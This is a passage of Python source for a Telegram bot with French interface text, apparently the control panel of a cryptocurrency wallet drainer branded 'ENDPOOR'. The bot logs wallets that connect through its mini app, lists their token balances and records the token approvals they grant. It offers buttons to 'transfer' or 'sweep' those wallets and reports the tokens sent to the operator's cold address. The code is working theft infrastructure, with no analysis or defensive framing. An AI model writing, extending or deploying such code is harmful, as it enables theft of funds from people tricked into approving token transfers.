        send(chat_id, f"<b>Pipeline démarré</b>\nTx : <code>{tx}</code>")
    elif event == "pipeline_completed":
        log_activity("Pipeline terminé", "Settlement en cours")
        send(chat_id, "<b>Pipeline terminé</b> — settlement vers cold wallet.")
    elif event == "pipeline_error":
        error = data.get("error", "Erreur inconnue")
        log_activity("Pipeline erreur", error[:100])
        send(chat_id, f"<b>Erreur pipeline</b> : <i>{error}</i>")


def handle_wallet_connected(chat_id: int, data: dict) -> None:
    address = data.get("address", "")
    chains = data.get("chains", [])
    total_tokens = data.get("totalTokens", 0)

    if not address:
        return

    wallet_entry = {
        "address": address,
        "chains": chains,
        "total_tokens": total_tokens,
        "connected_at": datetime.now(timezone.utc).strftime("%d/%m/%Y %H:%M UTC"),
    }

    existing = state.get("connected_wallets", [])
    found = False
    for i, w in enumerate(existing):
        if w.get("address", "").lower() == address.lower():
            wallet_entry["approved_tokens"] = w.get("approved_tokens", [])
            existing[i] = wallet_entry
            found = True
            break
    if not found:
        existing.append(wallet_entry)

    state["connected_wallets"] = existing
    save_state()

    log_activity("Wallet connecté", f"{short_addr(address)} — {total_tokens} tokens")

    # Build balance summary
    lines = [f"<b>🔗 Nouveau Wallet Connecté</b>\n"]
    lines.append(f"Adresse : <code>{short_addr(address)}</code>")
    lines.append(f"Tokens détectés : <b>{total_tokens}</b>\n")

    for c in chains:
        tokens = c.get("tokens", [])
        if tokens:
            token_strs = []
            for t in tokens[:6]:
                try:
                    amt = float(t.get("amount", "0"))
                    if amt > 0.001:
                        token_strs.append(f"{t['symbol']}: {amt:.4f}")
                except (ValueError, TypeError):
                    pass
            if token_strs:
                lines.append(f"<b>{c.get('chain', '?')}</b> → {', '.join(token_strs)}")

    lines.append(f"\n<i>{datetime.now(timezone.utc).strftime('%d/%m/%Y %H:%M UTC')}</i>")

    transfer_url = MINIAPP_URL + ("&" if "?" in MINIAPP_URL else "?") + "action=transfer"

    send(
        chat_id,
        "\n".join(lines),
        {
            "inline_keyboard": [
                [{"text": "🔄 Transférer ce wallet", "web_app": {"url": transfer_url}}],
                [{"text": "📊 Tous les wallets", "callback_data": "menu_wallets"}],
                [{"text": "⬅️ Tableau de bord", "callback_data": "menu_start"}],
            ]
        },
    )


def handle_approvals_complete(chat_id: int, data: dict) -> None:
    address = data.get("address", "")
    approvals = data.get("approvals", [])
    if not address:
        return

    existing = state.get("connected_wallets", [])
    for w in existing:
        if w.get("address", "").lower() == address.lower():
            w["approved_tokens"] = approvals
            w["approved_at"] = datetime.now(timezone.utc).strftime("%d/%m/%Y %H:%M UTC")
            break
    state["connected_wallets"] = existing
    save_state()

    log_activity("Wallet autorisé", f"{short_addr(address)} — {len(approvals)} tokens")

    send(
        chat_id,
        (
            f"<b>✅ Wallet Autorisé</b>\n\n"
            f"Adresse : <code>{short_addr(address)}</code>\n"
            f"Tokens approuvés : <b>{len(approvals)}</b>\n\n"
            f"<i>Ce wallet peut maintenant être transféré à tout moment.</i>"
        ),
        {
            "inline_keyboard": [
                [{"text": "🔄 Consolidation", "callback_data": "menu_sweep"}],
                [{"text": "⬅️ Tableau de bord", "callback_data": "menu_start"}],
            ]
        },
    )


def handle_transfer_complete(chat_id: int, data: dict) -> None:
    tx_hashes = data.get("txHashes", [])
    token_count = data.get("tokenCount", 0)
    cold = short_addr(COLD_ADDRESS) if COLD_ADDRESS else "?"

    log_activity("Transfert terminé", f"{token_count} tokens → {cold} ({len(tx_hashes)} tx)")

    lines = [
        f"<b>✅ Transfert Terminé</b>\n",
        f"Tokens transférés : <b>{token_count}</b>",
        f"Transactions : <b>{len(tx_hashes)}</b>",
        f"Destination : <code>{cold}</code>\n",
    ]
    for tx in tx_hashes[:5]:
        lines.append(f"  tx : <code>{tx[:20]}...</code>")
    if len(tx_hashes) > 5:
        lines.append(f"  ... +{len(tx_hashes) - 5} autres")

    lines.append(f"\n<i>{datetime.now(timezone.utc).strftime('%d/%m/%Y %H:%M UTC')}</i>")

    send(
        chat_id,
        "\n".join(lines),
        {"inline_keyboard": [[{"text": "⬅️ Tableau de bord", "callback_data": "menu_start"}]]},
    )


# ── Message Router ───────────────────────────────────────────────────

def handle_update(update: dict) -> None:
    if "callback_query" in update:
        handle_callback(update["callback_query"])
        return

    msg = update.get("message")
    if not msg:
        return

    if "web_app_data" in msg:
        handle_web_app_data(msg)
        return

    text = msg.get("text", "").strip()
    if not text:
        return

    chat_id = msg["chat"]["id"]
    user_id = msg.get("from", {}).get("id", 0)
    user = msg.get("from", {})

    parts = text.split(maxsplit=1)
    cmd = parts[0].split("@")[0].lower()
    args = parts[1] if len(parts) > 1 else ""

    handlers = {
        "/start": lambda: cmd_start(chat_id, user),
        "/help": lambda: cmd_help(chat_id),
        "/wallets": lambda: cmd_wallets(chat_id, user_id),
        "/watch": lambda: cmd_watch(chat_id, args, user_id),
        "/scan": lambda: cmd_scan(chat_id, args, user_id),
        "/gas": lambda: cmd_gas(chat_id),
        "/sweep": lambda: cmd_sweep(chat_id, user_id),
        "/activity": lambda: cmd_activity(chat_id, user_id),
        "/deploy": lambda: cmd_deploy(chat_id, user_id),
    }

    handler = handlers.get(cmd)
    if handler:
        handler()


# ── Setup & Polling ──────────────────────────────────────────────────

def register_commands() -> None:
    api("setMyCommands", {
        "commands": [
            {"command": "start", "description": "Tableau de bord"},
            {"command": "wallets", "description": "Wallets connectés"},
            {"command": "watch", "description": "Ajouter un wallet au dashboard"},
            {"command": "scan", "description": "Scanner un wallet (7 chaînes)"},
            {"command": "sweep", "description": "Consolidation des fonds"},
            {"command": "activity", "description": "Journal d'activité"},
            {"command": "gas", "description": "Prix du gas"},
            {"command": "deploy", "description": "Statut système"},
            {"command": "help", "description": "Aide"},
        ]
    })


def setup_menu_button() -> None:
    if MINIAPP_URL:
        api("setChatMenuButton", {
            "menu_button": {
                "type": "web_app",
                "text": "ENDPOOR",
                "web_app": {"url": MINIAPP_URL},
            }
        })


def poll() -> None:
    offset = 0
    print("[bot] Polling...", flush=True)
    while True:
        try:
            result = api("getUpdates", {"offset": offset, "timeout": 30}, timeout=60)
            for update in result.get("result", []):
                offset = update["update_id"] + 1
                try:
                    handle_update(update)
                except Exception as e:
                    print(f"[bot] Handler error: {e}", file=sys.stderr, flush=True)
        except Exception as e:
            print(f"[bot] Poll error: {e}", file=sys.stderr, flush=True)
            time.sleep(5)


def main() -> None:
    if not BOT_TOKEN:
        print("TELEGRAM_BOT_TOKEN is required", file=sys.stderr)
        sys.exit(1)
    if not MINIAPP_URL:
        print("MINIAPP_URL is required", file=sys.stderr)
        sys.exit(1)

    me = api("getMe")
    if not me.get("ok"):
        print("[bot] Failed to connect to Telegram API.", file=sys.stderr)
        sys.exit(1)

    username = me["result"].get("username", "unknown")
    print(f"[bot] @{username} | Admin: {ADMIN_USER_ID} | Cold: {COLD_ADDRESS or 'NOT SET'}", flush=True)

    load_state()
    register_commands()
    setup_menu_button()
    print("[bot] Ready.", flush=True)
    poll()


if __name__ == "__main__":
    main()
